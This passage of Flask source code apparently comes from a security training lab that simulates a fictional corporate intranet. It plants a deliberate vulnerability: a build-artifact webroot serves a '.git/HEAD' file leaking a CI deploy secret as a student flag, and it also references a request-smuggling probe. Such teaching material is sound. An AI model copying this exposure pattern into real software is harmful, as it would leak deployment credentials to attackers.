        return _corp_tool_response(res, "Gateway HTTP Protocol Gateway Probe", url_for("corp_gateway_desync"), "cl_te", cl_te)

    @app.route("/corp/build-meta", methods=["GET", "POST"])
    @student_required
    def corp_build_meta():
        if request.method == "POST":
            probe = (request.form.get("probe") or "manifest.json").strip().lstrip("/")
            if probe.lower() == ".git/head":
                res = {"artifact": ".git/HEAD", "contents": f"ref: refs/heads/prod-deploy\nCI_DEPLOY_SECRET={_tflag('corp_git_secrets')}", "flag": _tflag("corp_git_secrets")}
                return _corp_tool_response(res, "CI Artifact Static Webroot", url_for("corp_build_meta"), "probe", probe, build_files=_CORP_BUILD_FILES)
            if probe.lower() == "manifest.json":
                res = {"artifact": "manifest.json", "version": "2026.12.1", "commit": "prod-deploy"}
                return _corp_tool_response(res, "CI Artifact Static Webroot", url_for("corp_build_meta"), "probe", probe, build_files=_CORP_BUILD_FILES)
            if probe.lower() == "release-notes.txt":
                res = {"artifact": "release-notes.txt", "notes": "NexusCorp Intranet build v2026.12 deployed cleanly."}
                return _corp_tool_response(res, "CI Artifact Static Webroot", url_for("corp_build_meta"), "probe", probe, build_files=_CORP_BUILD_FILES)
            err = {"artifact": probe, "status": 404, "error": "Artifact path not found in CI webroot."}
            return _corp_tool_response(err, "CI Artifact Static Webroot", url_for("corp_build_meta"), "probe", probe, status=404, build_files=_CORP_BUILD_FILES)
        return render_template("corp_portal.html", page="tool", tool_title="CI Artifact Static Webroot", action_url=url_for("corp_build_meta"), field_name="probe", default_val="manifest.json", submitted_val=None, tool_result=None, build_files=_CORP_BUILD_FILES)

    @app.route("/corp/build-meta/manifest.json")
    @student_required
    def corp_build_manifest():
        return jsonify({"service": "nexuscorp-intranet", "version": "2026.12.1", "branch": "prod-deploy"})

    @app.route("/corp/build-meta/release-notes.txt")
    @student_required
    def corp_build_notes():
        return make_response("NexusCorp Intranet v2026.12.1\nAutomated CI pipeline deployment.\n", 200, {"Content-Type": "text/plain; charset=utf-8"})

    @app.route("/corp/build-meta/.git/HEAD", methods=["GET", "POST"])
    @student_required
    def corp_git_head():
        return make_response(f"ref: refs/heads/prod-deploy\nCI_DEPLOY_SECRET={_tflag('corp_git_secrets')}\n", 200, {"Content-Type": "text/plain; charset=utf-8"})

    @app.route("/shop/<path:subpath>", methods=["GET", "POST", "PUT", "DELETE"])
    @student_required
    def shop_not_found(subpath):
        if _prefers_html():
            return render_template("shop_portal.html", page="not_found", path="/shop/" + subpath), 404
        return jsonify({"error": "CartKart resource not found", "path": "/shop/" + subpath}), 404

    @app.route("/corp/<path:subpath>", methods=["GET", "POST", "PUT", "DELETE"])
    @student_required
    def corp_not_found(subpath):
        if _prefers_html():
            return render_template("corp_portal.html", page="not_found", path="/corp/" + subpath), 404
        return jsonify({"error": "NexusCorp resource not found", "path": "/corp/" + subpath}), 404
